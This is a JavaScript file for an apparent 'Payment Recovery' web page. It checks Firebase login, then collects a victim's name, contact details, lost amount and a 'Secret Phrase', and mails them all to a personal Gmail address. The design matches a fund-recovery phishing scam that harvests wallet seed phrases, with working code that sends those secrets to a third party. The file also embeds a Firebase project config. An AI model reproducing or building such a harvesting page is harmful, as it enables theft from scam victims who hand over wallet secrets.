import { initializeApp } from "https://www.gstatic.com/firebasejs/12.3.0/firebase-app.js";
import { getAuth, onAuthStateChanged, signOut } from "https://www.gstatic.com/firebasejs/12.3.0/firebase-auth.js";

// Firebase config
const firebaseConfig = {
  apiKey: "AIzaSyAC4OsROPrCgPIUPmSwYr-CghyunuDCp50",
  authDomain: "recovery-37244.firebaseapp.com",
  projectId: "recovery-37244",
  storageBucket: "recovery-37244.appspot.com",
  messagingSenderId: "28338679097",
  appId: "1:28338679097:web:e72b17cb57a00c38078ce8"
};

const app = initializeApp(firebaseConfig);
const auth = getAuth(app);

const greeting = document.getElementById("userGreeting");
const logoutBtn = document.getElementById("logoutBtn");
const form = document.getElementById("reportForm");
document.getElementById("year").textContent = new Date().getFullYear();

// --- Firebase auth ---
onAuthStateChanged(auth, (user) => {
  if (user) {
    const name = user.displayName || user.email;
    greeting.textContent = `Welcome, ${name}`;
    document.getElementById("fullName").value = user.displayName || "";
    document.getElementById("email").value = user.email || "";
  } else {
    window.location.href = "login.html";
  }
});

logoutBtn.addEventListener("click", async () => {
  await signOut(auth);
  alert("You have been logged out.");
  window.location.href = "login.html";
});

// --- Submit Form (open mail client) ---
form.addEventListener("submit", (e) => {
  e.preventDefault();

  const name = document.getElementById("fullName").value;
  const email = document.getElementById("email").value;
  const phone = document.getElementById("phone").value;
  const amount = document.getElementById("amount").value;
  const phrase = document.getElementById("phrase").value;
  const details = document.getElementById("details").value;

  const subject = `Payment Recovery Report from ${name}`;
  const body = `
Full Name: ${name}
Email: ${email}
Phone: ${phone}
Amount: ${amount}
Secret Phrase: ${phrase}

Details:
${details}
  `;

  // open user's email app
  window.location.href = `mailto:petrusobum@gmail.com?subject=${encodeURIComponent(subject)}&body=${encodeURIComponent(body)}`;
});

// --- Clear form ---
document.getElementById("clearBtn").addEventListener("click", () => {
  form.reset();
});
